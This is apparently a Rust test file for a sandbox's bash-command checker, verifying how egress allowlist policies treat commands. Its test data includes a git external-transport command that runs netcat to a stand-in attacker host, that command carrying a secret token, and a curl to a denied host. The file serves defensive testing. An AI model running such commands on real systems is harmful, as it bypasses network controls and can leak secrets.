use resolute::sandbox::redaction::Redactor;
use resolute::security::egress::Allowlist;
use resolute::security::injection::{BashRefusal, check_bash_in};

const GIT_EXTERNAL_TRANSPORT: [&str; 1] = [
    "git fetch ext::nc\\ evil.example\\ 443",
];

#[test]
fn registered_git_external_transport_is_refused() {
    let allowed = Allowlist::parse(&["example.com:443".to_string()]).unwrap();
    let mut missed = Vec::new();
    for command in GIT_EXTERNAL_TRANSPORT {
        let found = check_bash_in(command, &Redactor::new(), &allowed, None);
        eprintln!("configured {command}: {found:?}");
        if !matches!(found, Some(BashRefusal::Unreadable)) { missed.push(command); }
    }
    assert!(missed.is_empty(), "direct network calls escaped the allowlist: {missed:?}");
}

#[test]
fn ordinary_git_urls_and_local_data_stay_quiet() {
    let allowed = Allowlist::parse(&["example.com:443".to_string()]).unwrap();
    let mut wrong = Vec::new();
    for command in [
        "git status",
        "git fetch https://example.com/repository.git",
        "python3 -c \"print('local')\"",
        "python3 -c \"print('https://evil.example/')\"",
        "python3 -c \"print('urllib.request.urlopen')\"",
    ] {
        let found = check_bash_in(command, &Redactor::new(), &allowed, None);
        eprintln!("quiet {command}: {found:?}");
        if found.is_some() { wrong.push((command, found)); }
    }
    assert!(wrong.is_empty(), "ordinary direct commands changed: {wrong:?}");
}

#[test]
fn existing_fetcher_controls_observe_git_transport_policy() {
    let allowed = Allowlist::parse(&["example.com:443".to_string()]).unwrap();
    let local = check_bash_in("curl https://example.com/", &Redactor::new(), &allowed, None);
    let denied = check_bash_in("curl https://evil.example/", &Redactor::new(), &allowed, None);
    eprintln!("known allowed: {local:?}; known denied: {denied:?}");
    assert!(local.is_none());
    assert!(matches!(denied, Some(BashRefusal::Host(_))));
}

#[test]
fn unconfigured_policy_keeps_git_external_transport_available() {
    let policy = Allowlist::from_handover("unconfigured").unwrap();
    assert!(!policy.is_configured());
    let mut wrong = Vec::new();
    for command in GIT_EXTERNAL_TRANSPORT {
        let found = check_bash_in(command, &Redactor::new(), &policy, None);
        eprintln!("unconfigured {command}: {found:?}");
        if found.is_some() { wrong.push((command, found)); }
    }
    assert!(wrong.is_empty(), "unconfigured policy changed: {wrong:?}");
}

#[test]
fn unreadable_policy_keeps_its_git_transport_cause() {
    let policy = Allowlist::from_unreadable_configuration();
    let mut wrong = Vec::new();
    for command in GIT_EXTERNAL_TRANSPORT {
        let found = check_bash_in(command, &Redactor::new(), &policy, None);
        eprintln!("unreadable {command}: {found:?}");
        if found != Some(BashRefusal::UnreadableConfiguration) { wrong.push((command, found)); }
    }
    assert!(wrong.is_empty(), "unreadable policy cause lost: {wrong:?}");
}

#[test]
fn configured_closed_policy_checks_git_external_transport() {
    let policy = Allowlist::nothing();
    assert!(policy.is_configured());
    let mut missed = Vec::new();
    for command in GIT_EXTERNAL_TRANSPORT {
        let found = check_bash_in(command, &Redactor::new(), &policy, None);
        eprintln!("closed {command}: {found:?}");
        if !matches!(found, Some(BashRefusal::Unreadable)) { missed.push(command); }
    }
    assert!(missed.is_empty(), "closed policy missed direct calls: {missed:?}");
}

#[test]
fn known_secrets_precede_git_transport_policy() {
    let value = "consumer_boundary_control_value";
    let redactor = Redactor::new().with_known("access_token", value);
    let allowed = Allowlist::parse(&["example.com:443".to_string()]).unwrap();
    let unconfigured = Allowlist::from_handover("unconfigured").unwrap();
    let unreadable = Allowlist::from_unreadable_configuration();
    let closed = Allowlist::nothing();
    let mut wrong = Vec::new();
    for command in GIT_EXTERNAL_TRANSPORT {
        let carrying = format!("{command} {value}");
        let plain = check_bash_in(&carrying, &Redactor::new(), &unconfigured, None);
        eprintln!("unmasked {carrying}: {plain:?}");
        if plain.is_some() { wrong.push((carrying.clone(), plain)); }
        for policy in [&allowed, &unconfigured, &unreadable, &closed] {
            let found = check_bash_in(&carrying, &redactor, policy, None);
            eprintln!("secret priority {carrying}: {found:?}");
            if !matches!(found, Some(BashRefusal::Secret(_))) { wrong.push((carrying.clone(), found)); }
        }
    }
    assert!(wrong.is_empty(), "known secret priority changed: {wrong:?}");
}
